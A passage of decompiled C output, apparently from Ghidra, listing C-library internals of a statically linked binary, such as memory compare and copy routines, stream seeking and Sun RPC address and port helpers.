      puVar3 = (undefined8 *)0x0;
      goto LAB_00419916;
    }
    DAT_0052f5a0 = DAT_0052f5a0 + 0x14;
    DAT_0052f598 = lVar1;
  }
  DAT_0052f3a8 = &LAB_00419818;
  lVar1 = (long)DAT_0052f590;
  DAT_0052f590 = DAT_0052f590 + 1;
  puVar3 = (undefined8 *)(lVar1 * 0x20 + DAT_0052f598);
  *puVar3 = 1;
LAB_00419916:
  FUN_0040ff83(auStack_28,1);
  return puVar3;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void FUN_0041992c(long param_1)

{
  _DAT_0053c228 = *(undefined8 *)(param_1 + 0x38);
  _DAT_0053c230 = *(undefined8 *)(param_1 + 0x58);
  return;
}



undefined1  [16] FUN_00419944(ulong param_1)

{
  undefined4 *puVar1;
  undefined8 uVar2;
  undefined1 auVar3 [16];
  undefined8 uStack_8;
  
  uVar2 = 0;
  syscall();
  DAT_0052f5a8 = 0xc;
  if (0xc < param_1) {
    puVar1 = (undefined4 *)FUN_0040c803();
    uVar2 = 0xffffffff;
    *puVar1 = 0xc;
  }
  auVar3._8_8_ = uStack_8;
  auVar3._0_8_ = uVar2;
  return auVar3;
}



long * FUN_00419970(long param_1,ulong *param_2)

{
  long *plVar1;
  long *plVar2;
  
  if (0xf < *param_2) {
    plVar2 = (long *)(*(long *)(param_1 + 0x28) + *(long *)(param_1 + 0x20));
    plVar1 = (long *)((long)param_2 + (*param_2 + 7 & 0xfffffffffffffff8));
    if ((plVar1 + 2 <= plVar2) &&
       ((long *)((long)plVar1 + (*plVar1 + 7U & 0xfffffffffffffff8)) <= plVar2)) {
      return plVar1;
    }
  }
  return (long *)0x0;
}



// WARNING: Removing unreachable block (ram,0x004199c6)

undefined8 FUN_004199b0(void)

{
  syscall();
  return 0x19;
}



undefined8 thunk_FUN_004199e4(ushort *param_1,undefined8 param_2,uint param_3)

{
  int iVar1;
  undefined8 uVar2;
  int iVar3;
  undefined4 *puVar4;
  long lVar5;
  undefined8 uVar6;
  undefined1 auStack_58 [40];
  undefined8 auStack_30 [2];
  
  auStack_30[0] = param_2;
  if (param_3 < 3) {
    iVar1 = *(int *)(param_1 + 0x28);
    if (iVar1 == 0) {
      FUN_0040fede(auStack_58,FUN_0041082d,param_1 + 0x2c);
      FUN_00410a11(param_1 + 0x2c);
    }
    if (((((*param_1 & 0x40) == 0) || (lVar5 = FUN_00411dd4(param_1), lVar5 == 0)) &&
        ((param_3 != 1 || (iVar3 = FUN_00419ac0(param_1,auStack_30), -1 < iVar3)))) &&
       (iVar3 = FUN_00419b48(param_1,auStack_30,param_3), -1 < iVar3)) {
      *param_1 = *param_1 & 0xffb8;
      uVar2 = *(undefined8 *)(param_1 + 4);
      uVar6 = 0;
      param_1[0x24] = 0;
      param_1[0x25] = 0;
      *(undefined1 *)(param_1 + 1) = 0;
      *(undefined8 *)(param_1 + 0xc) = uVar2;
      *(undefined8 *)(param_1 + 0x10) = uVar2;
      *(undefined8 *)(param_1 + 0x14) = uVar2;
      *(undefined8 *)(param_1 + 0x18) = uVar2;
    }
    else {
      uVar6 = 0xffffffff;
    }
    if (iVar1 == 0) {
      FUN_0040ff83(auStack_58,1);
    }
    return uVar6;
  }
  puVar4 = (undefined4 *)FUN_0040c803();
  *puVar4 = 0x16;
  return 0xffffffff;
}



undefined8 FUN_004199e4(ushort *param_1,undefined8 param_2,uint param_3)

{
  int iVar1;
  undefined8 uVar2;
  int iVar3;
  undefined4 *puVar4;
  long lVar5;
  undefined8 uVar6;
  undefined1 auStack_58 [40];
  undefined8 local_30 [2];
  
  local_30[0] = param_2;
  if (param_3 < 3) {
    iVar1 = *(int *)(param_1 + 0x28);
    if (iVar1 == 0) {
      FUN_0040fede(auStack_58,FUN_0041082d,param_1 + 0x2c);
      FUN_00410a11(param_1 + 0x2c);
    }
    if (((((*param_1 & 0x40) == 0) || (lVar5 = FUN_00411dd4(param_1), lVar5 == 0)) &&
        ((param_3 != 1 || (iVar3 = FUN_00419ac0(param_1,local_30), -1 < iVar3)))) &&
       (iVar3 = FUN_00419b48(param_1,local_30,param_3), -1 < iVar3)) {
      *param_1 = *param_1 & 0xffb8;
      uVar2 = *(undefined8 *)(param_1 + 4);
      uVar6 = 0;
      param_1[0x24] = 0;
      param_1[0x25] = 0;
      *(undefined1 *)(param_1 + 1) = 0;
      *(undefined8 *)(param_1 + 0xc) = uVar2;
      *(undefined8 *)(param_1 + 0x10) = uVar2;
      *(undefined8 *)(param_1 + 0x14) = uVar2;
      *(undefined8 *)(param_1 + 0x18) = uVar2;
    }
    else {
      uVar6 = 0xffffffff;
    }
    if (iVar1 == 0) {
      FUN_0040ff83(auStack_58,1);
    }
    return uVar6;
  }
  puVar4 = (undefined4 *)FUN_0040c803();
  *puVar4 = 0x16;
  return 0xffffffff;
}



int FUN_00419ac0(uint *param_1,long *param_2)

{
  uint uVar1;
  long lVar2;
  int iVar3;
  undefined4 *puVar4;
  int iVar5;
  long lVar6;
  
  uVar1 = *param_1;
  iVar5 = 0;
  if ((((uVar1 & 3) != 0) && (iVar5 = (uVar1 & 3) - 1, iVar5 != 0)) && ((uVar1 & 0x800) != 0)) {
    if ((1 < iVar5) || (param_1[0x11] != 0)) {
      return -1;
    }
    iVar5 = (iVar5 - (uint)*(byte *)((long)param_1 + 3)) + -1;
    if (0 < (int)param_1[0x12]) {
      iVar5 = iVar5 - (uint)*(byte *)((long)param_1 + 2);
    }
  }
  if ((uVar1 & 0x40) == 0) {
    iVar3 = (int)*(undefined8 *)(param_1 + 8);
  }
  else {
    iVar3 = (int)*(undefined8 *)(param_1 + 2);
  }
  lVar2 = *param_2;
  iVar5 = iVar5 + (iVar3 - param_1[6]);
  lVar6 = lVar2 - iVar5;
  *param_2 = lVar6;
  if (lVar2 < lVar6) {
    iVar5 = -iVar5;
  }
  if (iVar5 < 0) {
    puVar4 = (undefined4 *)FUN_0040c803();
    *puVar4 = 0x4b;
  }
  return iVar5;
}



ulong FUN_00419b48(long param_1,ulong *param_2)

{
  ulong uVar1;
  ulong uVar2;
  
  uVar1 = thunk_FUN_0041111c(*(undefined4 *)(param_1 + 4),*param_2);
  uVar2 = uVar1 & 0xffffffff;
  if (-1 < (long)uVar1) {
    *param_2 = uVar1;
    uVar2 = 0;
  }
  return uVar2;
}



undefined4 FUN_00419b68(undefined8 param_1,long param_2)

{
  int iVar1;
  undefined4 uVar2;
  undefined1 auStack_48 [40];
  
  iVar1 = *(int *)(param_2 + 0x50);
  if (iVar1 == 0) {
    FUN_0040fede(auStack_48,FUN_0041082d,param_2 + 0x58);
    FUN_00410a11(param_2 + 0x58);
  }
  uVar2 = FUN_00412d90(param_1,param_2);
  if (iVar1 == 0) {
    FUN_0040ff83(auStack_48,1);
  }
  return uVar2;
}



int FUN_00419bcc(undefined8 param_1,undefined8 param_2)

{
  byte bVar1;
  byte bVar2;
  byte *pbVar3;
  byte *pbVar4;
  undefined8 local_10;
  undefined8 local_8;
  
  pbVar3 = (byte *)&local_8;
  pbVar4 = (byte *)&local_10;
  local_8 = param_1;
  local_10 = param_2;
  do {
    bVar1 = *pbVar3;
    bVar2 = *pbVar4;
    pbVar3 = pbVar3 + 1;
    pbVar4 = pbVar4 + 1;
  } while (bVar1 == bVar2);
  return (uint)bVar1 - (uint)bVar2;
}



int FUN_00419bf6(ulong *param_1,ulong *param_2,ulong param_3)

{
  uint uVar1;
  int iVar2;
  ulong uVar3;
  ulong uVar4;
  sbyte sVar5;
  byte bVar6;
  ulong uVar7;
  ulong uVar8;
  ulong *puVar9;
  long lVar10;
  ulong uVar11;
  ulong *puVar12;
  ulong *puVar13;
  ulong uVar14;
  ulong *puVar15;
  ulong uVar16;
  ulong uVar17;
  ulong uVar18;
  ulong local_40;
  
  uVar18 = param_3;
  if (param_3 < 0x10) goto LAB_00419ed3;
  for (; ((ulong)param_2 & 7) != 0; param_2 = (ulong *)((long)param_2 + 1)) {
    lVar10 = (ulong)(byte)*param_1 - (ulong)(byte)*param_2;
    if (lVar10 != 0) {
      return (int)lVar10;
    }
    param_1 = (ulong *)((long)param_1 + 1);
    uVar18 = uVar18 - 1;
  }
  bVar6 = (byte)param_1 & 7;
  if (((ulong)param_1 & 7) == 0) {
    uVar8 = uVar18 >> 3;
    uVar1 = (uint)uVar8 & 3;
    if (uVar1 == 1) {
      uVar8 = uVar8 - 1;
      uVar16 = *param_1;
      uVar14 = *param_2;
      if (uVar8 != 0) {
        puVar13 = param_1 + 1;
        puVar9 = param_2 + 1;
        goto LAB_00419cb3;
      }
LAB_00419d0b:
      if (uVar16 != uVar14) goto LAB_00419e12;
      goto LAB_00419e92;
    }
    if ((uVar8 & 3) != 0) {
      uVar4 = *param_2;
      uVar11 = *param_1;
      if (uVar1 != 3) {
        puVar15 = param_1 + -2;
        puVar12 = param_2 + -2;
        uVar8 = uVar8 + 2;
        goto LAB_00419ce3;
      }
      puVar15 = param_1 + -1;
      puVar12 = param_2 + -1;
      uVar8 = uVar8 + 1;
      goto LAB_00419cd6;
    }
    if (uVar8 == 0) goto LAB_00419e92;
    uVar7 = *param_1;
    uVar3 = *param_2;
    puVar12 = param_2;
    puVar15 = param_1;
    do {
      uVar14 = uVar3;
      uVar16 = uVar7;
      uVar4 = puVar12[1];
      uVar11 = puVar15[1];
      if (uVar7 != uVar3) break;
LAB_00419cd6:
      uVar16 = uVar11;
      uVar14 = uVar4;
      uVar11 = puVar15[2];
      uVar4 = puVar12[2];
      if (uVar16 != uVar14) break;
LAB_00419ce3:
      uVar14 = uVar4;
      uVar16 = uVar11;
      if (uVar11 != uVar4) break;
      uVar8 = uVar8 - 4;
      uVar14 = puVar12[3];
      uVar16 = puVar15[3];
      if (uVar8 == 0) goto LAB_00419d0b;
      puVar13 = puVar15 + 4;
      puVar9 = puVar12 + 4;
LAB_00419cb3:
      uVar7 = *puVar13;
      uVar3 = *puVar9;
      puVar12 = puVar9;
      puVar15 = puVar13;
    } while (uVar16 == uVar14);
LAB_00419e12:
    iVar2 = FUN_00419bcc(uVar16,uVar14);
  }
  else {
    sVar5 = bVar6 * '\b';
    uVar8 = uVar18 >> 3;
    bVar6 = bVar6 * -8 + 0x40;
    puVar9 = (ulong *)((ulong)param_1 & 0xfffffffffffffff8);
    uVar1 = (uint)uVar8 & 3;
    if (uVar1 == 1) {
      local_40 = puVar9[1];
      uVar8 = uVar8 - 1;
      uVar4 = *puVar9;
      uVar11 = *param_2;
      if (uVar8 != 0) {
        puVar9 = puVar9 + 2;
        puVar13 = param_2 + 1;
        goto LAB_00419dc7;
      }
LAB_00419e74:
      uVar16 = uVar4 >> sVar5 | local_40 << (bVar6 & 0x3f);
      uVar14 = uVar11;
      if (uVar16 != uVar11) goto LAB_00419e12;
    }
    else {
      if ((uVar8 & 3) != 0) {
        uVar7 = *param_2;
        uVar3 = *puVar9;
        uVar11 = puVar9[1];
        if (uVar1 == 3) {
          puVar13 = param_2 + -1;
          uVar8 = uVar8 + 1;
          uVar17 = uVar7;
          goto LAB_00419e19;
        }
        puVar9 = puVar9 + -1;
        puVar13 = param_2 + -2;
        uVar8 = uVar8 + 2;
        uVar4 = uVar11;
        goto LAB_00419e3b;
      }
      if (uVar8 != 0) {
        local_40 = *puVar9;
        uVar3 = puVar9[1];
        puVar9 = puVar9 + 1;
        uVar7 = *param_2;
        puVar13 = param_2;
        do {
          uVar11 = puVar9[1];
          uVar16 = local_40 >> sVar5 | uVar3 << (bVar6 & 0x3f);
          uVar14 = uVar7;
          uVar17 = puVar13[1];
          if (uVar16 != uVar7) break;
LAB_00419e19:
          uVar4 = puVar9[2];
          uVar7 = puVar13[2];
          uVar16 = uVar3 >> sVar5 | uVar11 << (bVar6 & 0x3f);
          uVar3 = uVar11;
          uVar14 = uVar17;
          if (uVar16 != uVar17) break;
LAB_00419e3b:
          local_40 = puVar9[3];
          uVar11 = puVar13[3];
          uVar16 = uVar3 >> sVar5 | uVar4 << (bVar6 & 0x3f);
          uVar14 = uVar7;
          if (uVar16 != uVar7) break;
          uVar8 = uVar8 - 4;
          if (uVar8 == 0) goto LAB_00419e74;
          puVar9 = puVar9 + 4;
          puVar13 = puVar13 + 4;
LAB_00419dc7:
          uVar3 = *puVar9;
          uVar7 = *puVar13;
          uVar16 = uVar4 >> sVar5 | local_40 << (bVar6 & 0x3f);
          uVar14 = uVar11;
        } while (uVar16 == uVar11);
        goto LAB_00419e12;
      }
    }
LAB_00419e92:
    iVar2 = 0;
  }
  if (iVar2 != 0) {
    return iVar2;
  }
  param_3 = (ulong)((uint)uVar18 & 7);
  param_1 = (ulong *)((long)param_1 + (uVar18 & 0xfffffffffffffff8));
  param_2 = (ulong *)((long)param_2 + (uVar18 & 0xfffffffffffffff8));
LAB_00419ed3:
  while( true ) {
    if (param_3 == 0) {
      return 0;
    }
    lVar10 = (ulong)(byte)*param_1 - (ulong)(byte)*param_2;
    if (lVar10 != 0) break;
    param_1 = (ulong *)((long)param_1 + 1);
    param_2 = (ulong *)((long)param_2 + 1);
    param_3 = param_3 - 1;
  }
  return (int)lVar10;
}



undefined1  [16] FUN_00419eec(long param_1,long param_2,ulong param_3)

{
  ulong *puVar1;
  sbyte sVar2;
  byte bVar3;
  uint uVar4;
  ulong *puVar5;
  ulong uVar6;
  ulong *puVar7;
  ulong uVar8;
  ulong uVar9;
  ulong *puVar10;
  ulong *puVar11;
  ulong uVar12;
  ulong uVar13;
  ulong uVar14;
  undefined1 auVar15 [16];
  undefined8 uStack_38;
  
  if (param_3 <= (ulong)(param_1 - param_2)) {
    FUN_00412e50();
    goto LAB_0041a1bb;
  }
  puVar7 = (ulong *)(param_2 + param_3);
  puVar11 = (ulong *)(param_1 + param_3);
  if (0xf < param_3) {
    uVar12 = (ulong)((uint)puVar11 & 7);
    uVar13 = param_3 - uVar12;
    for (; uVar12 != 0; uVar12 = uVar12 - 1) {
      puVar7 = (ulong *)((long)puVar7 + -1);
      puVar11 = (ulong *)((long)puVar11 + -1);
      *(undefined1 *)puVar11 = *(undefined1 *)puVar7;
    }
    bVar3 = (byte)puVar7 & 7;
    if (((ulong)puVar7 & 7) == 0) {
      uVar12 = 0;
      uVar8 = uVar13 >> 3;
      puVar1 = puVar11;
      puVar5 = puVar7;
      switch((uint)uVar8 & 7) {
      case 0:
        if (uVar8 == 0) goto LAB_0041a193;
        uVar6 = puVar7[-1];
        puVar5 = puVar7 + -8;
        puVar1 = puVar11 + -7;
        while( true ) {
          uVar12 = puVar5[6];
          puVar1[6] = uVar6;
LAB_0041a025:
          uVar6 = puVar5[5];
          puVar1[5] = uVar12;
LAB_0041a02d:
          uVar12 = puVar5[4];
          puVar1[4] = uVar6;
LAB_0041a035:
          uVar6 = puVar5[3];
          puVar1[3] = uVar12;
LAB_0041a03d:
          uVar12 = puVar5[2];
          puVar1[2] = uVar6;
LAB_0041a045:
          uVar6 = puVar5[1];
          puVar1[1] = uVar12;
LAB_0041a04d:
          uVar12 = *puVar5;
          *puVar1 = uVar6;
          puVar1 = puVar1 + -8;
          uVar8 = uVar8 - 8;
          if (uVar8 == 0) break;
          puVar5 = puVar5 + -8;
switchD_00419f71_default:
          uVar6 = puVar5[7];
          puVar1[7] = uVar12;
        }
        break;
      case 1:
        uVar8 = uVar8 - 1;
        puVar5 = puVar7 + -9;
        puVar1 = puVar11 + -8;
        uVar12 = puVar7[-1];
        if (uVar8 != 0) goto switchD_00419f71_default;
        break;
      case 2:
        uVar6 = puVar7[-1];
        puVar5 = puVar7 + -2;
        puVar1 = puVar11 + -1;
        uVar8 = uVar8 + 6;
        goto LAB_0041a04d;
      case 3:
        uVar12 = puVar7[-1];
        puVar5 = puVar7 + -3;
        puVar1 = puVar11 + -2;
        uVar8 = uVar8 + 5;
        goto LAB_0041a045;
      case 4:
        uVar6 = puVar7[-1];
        puVar5 = puVar7 + -4;
        puVar1 = puVar11 + -3;
        uVar8 = uVar8 + 4;
        goto LAB_0041a03d;
      case 5:
        uVar12 = puVar7[-1];
        puVar5 = puVar7 + -5;
        puVar1 = puVar11 + -4;
        uVar8 = uVar8 + 3;
        goto LAB_0041a035;
      case 6:
        uVar6 = puVar7[-1];
        puVar5 = puVar7 + -6;
        puVar1 = puVar11 + -5;
        uVar8 = uVar8 + 2;
        goto LAB_0041a02d;
      case 7:
        uVar12 = puVar7[-1];
        puVar5 = puVar7 + -7;
        puVar1 = puVar11 + -6;
        uVar8 = uVar8 + 1;
        goto LAB_0041a025;
      default:
        goto switchD_00419f71_default;
      }
      puVar1[7] = uVar12;
    }
    else {
      sVar2 = bVar3 * '\b';
      uVar12 = uVar13 >> 3;
      puVar1 = (ulong *)((ulong)puVar7 & 0xfffffffffffffff8);
      bVar3 = bVar3 * -8 + 0x40;
      uVar4 = (uint)uVar12 & 3;
      puVar5 = puVar1 + 1;
      if (uVar4 == 1) {
        puVar5 = puVar1 + -5;
        uVar12 = uVar12 - 1;
        puVar10 = puVar11 + -4;
        uVar8 = puVar1[-1];
        uVar6 = *puVar1;
        if (uVar12 != 0) goto LAB_0041a10f;
      }
      else {
        if ((uVar12 & 3) == 0) {
          if (uVar12 != 0) {
            puVar5 = puVar1 + -4;
            uVar14 = puVar1[-1];
            puVar10 = puVar11 + -3;
            uVar8 = *puVar1;
            goto LAB_0041a128;
          }
          goto LAB_0041a193;
        }
        if (uVar4 == 2) {
          puVar5 = puVar1 + -2;
          uVar6 = puVar1[-1];
          puVar10 = puVar11 + -1;
          uVar12 = uVar12 + 2;
          uVar9 = *puVar1;
          goto LAB_0041a15a;
        }
        uVar8 = 0;
        uVar6 = 0;
        puVar10 = puVar11;
        if (uVar4 != 3) goto LAB_0041a10f;
        puVar5 = puVar1 + -3;
        uVar9 = puVar1[-1];
        puVar10 = puVar11 + -2;
        uVar12 = uVar12 + 1;
        uVar14 = *puVar1;
        while( true ) {
          uVar6 = puVar5[1];
          puVar10[1] = uVar9 >> sVar2 | uVar14 << (bVar3 & 0x3f);
LAB_0041a15a:
          uVar8 = *puVar5;
          *puVar10 = uVar6 >> sVar2 | uVar9 << (bVar3 & 0x3f);
          puVar10 = puVar10 + -4;
          uVar12 = uVar12 - 4;
          if (uVar12 == 0) break;
          puVar5 = puVar5 + -4;
LAB_0041a10f:
          uVar14 = puVar5[3];
          puVar10[3] = uVar8 >> sVar2 | uVar6 << (bVar3 & 0x3f);
LAB_0041a128:
          uVar9 = puVar5[2];
          puVar10[2] = uVar14 >> sVar2 | uVar8 << (bVar3 & 0x3f);
        }
      }
      puVar10[3] = uVar8 >> sVar2 | uVar6 << (bVar3 & 0x3f);
    }
LAB_0041a193:
    param_3 = (ulong)((uint)uVar13 & 7);
    puVar7 = (ulong *)((long)puVar7 - (uVar13 & 0xfffffffffffffff8));
    puVar11 = (ulong *)((long)puVar11 - (uVar13 & 0xfffffffffffffff8));
  }
  for (; param_3 != 0; param_3 = param_3 - 1) {
    puVar7 = (ulong *)((long)puVar7 + -1);
    puVar11 = (ulong *)((long)puVar11 + -1);
    *(undefined1 *)puVar11 = *(undefined1 *)puVar7;
  }
LAB_0041a1bb:
  auVar15._8_8_ = uStack_38;
  auVar15._0_8_ = param_1;
  return auVar15;
}



int FUN_0041a1cc(uint param_1)

{
  int iVar1;
  char cVar2;
  
  cVar2 = '\x01';
  if ((short)param_1 == 0) {
    param_1 = (int)param_1 >> 0x10;
    cVar2 = '\x11';
  }
  if ((char)param_1 == '\0') {
    cVar2 = cVar2 + '\b';
    param_1 = (int)param_1 >> 8;
  }
  if ((param_1 & 0xf) == 0) {
    cVar2 = cVar2 + '\x04';
    param_1 = (int)param_1 >> 4;
  }
  if ((param_1 & 3) == 0) {
    cVar2 = cVar2 + '\x02';
    param_1 = (int)param_1 >> 2;
  }
  iVar1 = 0;
  if (param_1 != 0) {
    iVar1 = (int)cVar2 + (param_1 + 1 & 1);
  }
  return iVar1;
}



undefined4 * FUN_0041a24e(void)

{
  undefined4 uVar1;
  long lVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  undefined1 auStack_48 [8];
  long local_40;
  
  lVar2 = FUN_004157f5();
  puVar3 = *(undefined4 **)(lVar2 + 0xb0);
  if (puVar3 == (undefined4 *)0x0) {
    puVar3 = (undefined4 *)FUN_00414368(1,0x60);
    if (puVar3 == (undefined4 *)0x0) {
      return (undefined4 *)0x0;
    }
    *(undefined4 **)(lVar2 + 0xb0) = puVar3;
  }
  if (puVar3[0x17] == 0) {
    puVar4 = &DAT_0053c1e0;
    puVar5 = puVar3 + 6;
    for (lVar2 = 6; lVar2 != 0; lVar2 = lVar2 + -1) {
      *puVar5 = *puVar4;
      puVar4 = puVar4 + 1;
      puVar5 = puVar5 + 1;
    }
    *(undefined ***)(puVar3 + 0xe) = &PTR_LAB_0041f820;
    puVar4 = puVar3 + 6;
    puVar5 = puVar3;
    for (lVar2 = 6; lVar2 != 0; lVar2 = lVar2 + -1) {
      *puVar5 = *puVar4;
      puVar4 = puVar4 + 1;
      puVar5 = puVar5 + 1;
    }
    FUN_00418e78(auStack_48,puVar3 + 0x12,0x14);
    FUN_00417d10(auStack_48,puVar3);
    FUN_00417d10(auStack_48,puVar3 + 6);
    uVar1 = (**(code **)(local_40 + 0x20))(auStack_48);
    puVar3[0x17] = uVar1;
    if (*(code **)(local_40 + 0x38) != (code *)0x0) {
      (**(code **)(local_40 + 0x38))(auStack_48);
    }
  }
  return puVar3;
}



bool FUN_0041a308(undefined8 param_1,long param_2)

{
  int iVar1;
  
  iVar1 = FUN_0041885d();
  if ((((iVar1 != 0) && (iVar1 = FUN_00418cc5(param_1,param_2 + 8,0xff), iVar1 != 0)) &&
      (iVar1 = FUN_004188b2(param_1,param_2 + 0x10), iVar1 != 0)) &&
     (iVar1 = FUN_004188b2(param_1,param_2 + 0x14), iVar1 != 0)) {
    iVar1 = FUN_0041a7f5(param_1,param_2 + 0x20,param_2 + 0x18,0x10,4,FUN_004188b2);
    return iVar1 != 0;
  }
  return false;
}



ulong FUN_0041a384(undefined4 param_1,short *param_2)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  undefined4 *puVar4;
  int *piVar5;
  ulong uVar6;
  short local_38 [12];
  
  if (param_2 == (short *)0x0) {
    FUN_00412ec0(local_38,0,0x10);
    local_38[0] = 2;
    param_2 = local_38;
  }
  else if (*param_2 != 2) {
    puVar4 = (undefined4 *)FUN_0040c803();
    *puVar4 = 0x60;
    return 0xffffffff;
  }
  if (DAT_0052f5b0 == 0) {
    iVar2 = FUN_00411010();
    DAT_0052f5b0 = (short)((long)iVar2 % 0x1a8) + 600;
  }
  piVar5 = (int *)FUN_0040c803();
  iVar2 = 0;
  uVar6 = 0xffffffff;
  *piVar5 = 0x62;
  while ((((byte)(uVar6 >> 0x1f) & iVar2 < 0x1a8) != 0 && (*piVar5 == 0x62))) {
    uVar1 = DAT_0052f5b0 + 1;
    param_2[1] = DAT_0052f5b0 >> 8 | DAT_0052f5b0 << 8;
    DAT_0052f5b0 = 600;
    if ((short)uVar1 < 0x400) {
      DAT_0052f5b0 = uVar1;
    }
    iVar2 = iVar2 + 1;
    uVar3 = FUN_004136c4(param_1,param_2,0x10);
    uVar6 = (ulong)uVar3;
  }
  return uVar6;
}



undefined8 FUN_0041a468(undefined8 *param_1)

{
  undefined8 uVar1;
  bool bVar2;
  int iVar3;
  int iVar4;
  long lVar5;
  undefined4 *unaff_RBX;
  undefined4 *puVar6;
  int iVar7;
  undefined4 *puVar8;
  char *pcVar9;
  undefined4 *puVar10;
  undefined4 auStack_1068 [1024];
  undefined4 local_68 [4];
  short local_58;
  int local_38 [2];
  undefined4 *local_30;
  
  iVar3 = FUN_0041388c(2,2,0);
  pcVar9 = "__get_myaddress: socket";
  puVar6 = unaff_RBX;
  if (-1 < iVar3) {
    local_38[0] = 0x1000;
    local_30 = auStack_1068;
    iVar4 = FUN_00415cf4(iVar3,0x8912,local_38);
    bVar2 = true;
    puVar6 = local_30;
    iVar7 = local_38[0];
    if (iVar4 < 0) {
      pcVar9 = "__get_myaddress: ioctl (get interface configuration)";
      puVar6 = unaff_RBX;
    }
    else {
      while( true ) {
        while (iVar7 == 0) {
          if (!bVar2) {
            FUN_00410f28(iVar3);
            return 0;
          }
          bVar2 = false;
          puVar6 = local_30;
          iVar7 = local_38[0];
        }
        puVar8 = puVar6;
        puVar10 = local_68;
        for (lVar5 = 10; lVar5 != 0; lVar5 = lVar5 + -1) {
          *puVar10 = *puVar8;
          puVar8 = puVar8 + 1;
          puVar10 = puVar10 + 1;
        }
        iVar4 = FUN_00415cf4(iVar3,0x8913,local_68);
        if (iVar4 < 0) break;
        if (((((int)local_58 & 1U) != 0) && (*(short *)(puVar6 + 4) == 2)) &&
           (((uint)(int)local_58 >> 3 & 1) != 0 || !bVar2)) goto LAB_0041a4df;
        puVar6 = puVar6 + 10;
        iVar7 = iVar7 + -0x28;
      }
      pcVar9 = "__get_myaddress: ioctl";
    }
  }
  FUN_004119e4(pcVar9);
  FUN_0041503c(1);
LAB_0041a4df:
  *param_1 = *(undefined8 *)(puVar6 + 4);
  uVar1 = *(undefined8 *)(puVar6 + 6);
  *(undefined2 *)((long)param_1 + 2) = 0x6f00;
  param_1[1] = uVar1;
  FUN_00410f28(iVar3);
  return 1;
}



undefined4 FUN_0041a5aa(undefined8 param_1,undefined8 param_2)

{
  int iVar1;
  long lVar2;
  undefined8 in_stack_ffffffffffffff98;
  undefined4 uVar3;
  undefined8 in_stack_ffffffffffffffa0;
  undefined4 uVar4;
  undefined8 local_58;
  undefined8 local_50;
  undefined8 local_48;
  undefined8 local_40;
  undefined1 local_38 [24];
  undefined4 local_20;
  undefined4 local_1c;
  
  uVar3 = (undefined4)((ulong)in_stack_ffffffffffffff98 >> 0x20);
  uVar4 = (undefined4)((ulong)in_stack_ffffffffffffffa0 >> 0x20);
  local_1c = 0xffffffff;
  iVar1 = FUN_0041a468(local_38);
  if ((iVar1 != 0) &&
     (lVar2 = FUN_00417006(local_38,100000,2,5,0,&local_1c,CONCAT44(uVar3,400),CONCAT44(uVar4,400)),
     lVar2 != 0)) {
    local_48 = 0;
    local_40 = 0;
    local_58 = param_1;
    local_50 = param_2;
    (*(code *)**(undefined8 **)(lVar2 + 8))
              (lVar2,2,FUN_00417ac0,&local_58,&LAB_00418b13,&local_20,0x3c,0);
    (**(code **)(*(long *)(lVar2 + 8) + 0x20))(lVar2);
    return local_20;
  }
  return 0;
}



int FUN_0041a784(void)

{
  if (DAT_0052f5b4 == 0) {
    DAT_0052f5b4 = FUN_00415c58();
  }
  return DAT_0052f5b4;
}



int FUN_0041a7f5(int *param_1,long *param_2,uint *param_3,uint param_4,uint param_5,code *param_6)

{
  uint uVar1;
  int iVar2;
  long lVar3;
  uint uVar4;
  
  lVar3 = *param_2;
  iVar2 = FUN_004188b2(param_1,param_3);
  if ((iVar2 == 0) ||
     (((uVar1 = *param_3, param_4 < uVar1 || ((uint)(0xffffffff / (ulong)param_5) < uVar1)) &&
      (*param_1 != 2)))) {
    return 0;
  }
  if (lVar3 == 0) {
    if (*param_1 == 1) {
      if (uVar1 != 0) {
        lVar3 = FUN_00413b00(uVar1 * param_5);
        *param_2 = lVar3;
        if (lVar3 == 0) {
          FUN_00419b68("xdr_array: out of memory\n",PTR_DAT_00528930);
          return 0;
        }
        FUN_00412ec0(lVar3,0,uVar1 * param_5);
        goto LAB_0041a8ab;
      }
    }
    else if (*param_1 != 2) goto LAB_0041a8ab;
    iVar2 = 1;
  }
  else {
LAB_0041a8ab:
    iVar2 = 1;
    for (uVar4 = 0; iVar2 != 0 && uVar4 < uVar1; uVar4 = uVar4 + 1) {
      iVar2 = (*param_6)(param_1,lVar3,0xffffffff);
      lVar3 = lVar3 + (ulong)param_5;
    }
    if (*param_1 == 2) {
      FUN_00414693(*param_2);
      *param_2 = 0;
    }
  }
  return iVar2;
}



int FUN_0041a91c(char *param_1,int param_2,int param_3,long param_4,long *param_5,
                undefined8 *param_6)

{
  char cVar1;
  undefined8 uVar2;
  bool bVar3;
  uint uVar4;
  short sVar5;
  int iVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  long lVar10;
  long lVar11;
  long lVar12;
  int *piVar13;
  ulong uVar14;
  undefined4 *puVar15;
  int iVar16;
  ulong uVar17;
  int local_12c;
  uint local_124;
  int local_120;
  ushort local_11c;
  uint local_110;
  uint local_10c;
  undefined8 local_108;
  int local_100;
  int local_f4;
  undefined8 local_f0;
  undefined8 local_e0;
  undefined8 local_d8;
  undefined8 local_d0;
  uint local_c8;
  int local_c4;
  int local_b8;
  undefined4 local_b4;
  int local_ac;
  int local_a8;
  int local_a4;
  undefined1 local_98 [32];
  short local_78 [2];
  undefined4 local_74;
  undefined1 local_70 [24];
  long local_58;
  int local_50;
  undefined4 local_4c;
  int local_48;
  undefined2 local_44;
  
  lVar10 = FUN_00413b00(0x200);
  lVar11 = FUN_00413b00(0x401);
  if (((lVar10 == 0 || lVar11 == 0) || (param_3 == 0)) || (*param_1 == '\0')) {
    iVar16 = -1;
    local_12c = -1;
    local_10c = 0xffffffff;
LAB_0041afc9:
    puVar15 = (undefined4 *)FUN_0041b34c();
    *puVar15 = 0xffffffff;
    local_11c = (ushort)local_10c;
LAB_0041afdc:
    if (local_12c != -1) {
      FUN_00410f28(local_12c);
    }
    FUN_00414693(lVar11);
    FUN_00414693(lVar10);
    iVar6 = iVar16;
    if (iVar16 != -1) {
      iVar6 = -1;
      FUN_0040fede(local_98,FUN_0041082d,&DAT_0052f5c0);
      FUN_00410a11(&DAT_0052f5c0);
      DAT_00528d70 = local_11c;
      DAT_0052f5e8 = iVar16;
      FUN_0040ff83(local_98,1);
    }
    return iVar6;
  }
  lVar12 = FUN_00413250(param_1);
  cVar1 = param_1[lVar12 + -1];
